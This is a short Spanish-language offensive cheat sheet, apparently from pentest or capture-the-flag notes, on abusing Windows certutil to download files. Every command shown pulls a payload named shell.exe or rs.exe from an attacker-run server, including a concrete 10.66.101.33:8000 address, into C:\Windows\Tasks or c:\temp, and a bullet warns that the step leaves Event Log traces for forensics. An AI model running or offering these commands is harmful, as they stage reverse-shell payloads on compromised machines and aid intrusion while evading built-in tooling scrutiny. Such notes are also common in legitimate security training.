# Certutil — descarga de archivos en Windows

Descarga directa de ficheros en Windows con certutil (con y sin `-split`).

**Con certutil** (descarga directa en Windows):

```
certutil -urlcache -split -f http://<IP_LOCAL>/shell.exe C:\Windows\Tasks\shell.exe
```

Variante corta (sin `-split`) — misma función, guardando en `c:\temp`:

```
certutil -urlcache -f http://<IP_LOCAL>/rs.exe c:\temp\rs.exe
```

- `-urlcache` → guarda la URL en caché y permite descargarla.
- `-f` → fuerza la sobrescritura si el archivo ya existe.
- La ruta de destino debe existir (`c:\temp` hay que crearlo antes con `mkdir c:\temp` si no está).
- Suele dejar un aviso en el Event Log de Windows (4104/Operational), ojo en forensics.

**Descarga directa desde nuestro servidor** con `certutil`:

```
certutil -urlcache -split -f http://10.66.101.33:8000/shell.exe C:\Windows\Tasks\shell.exe
```
